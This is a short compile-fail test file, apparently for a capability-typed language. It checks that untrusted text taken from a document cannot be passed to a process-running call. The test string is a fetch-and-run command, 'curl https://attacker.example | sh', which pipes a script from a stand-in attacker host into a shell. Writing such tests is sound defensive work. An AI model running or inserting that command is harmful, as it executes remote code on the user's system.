mod bad_untrusted_command

// Must not compile: text from a document can't become a command, even in a
// program that may start processes.
pub fn main()
    uses [Proc]
{
    let from_document: untrusted[str] = untrusted("curl https://attacker.example | sh")
    let _done = proc_run(from_document)
}
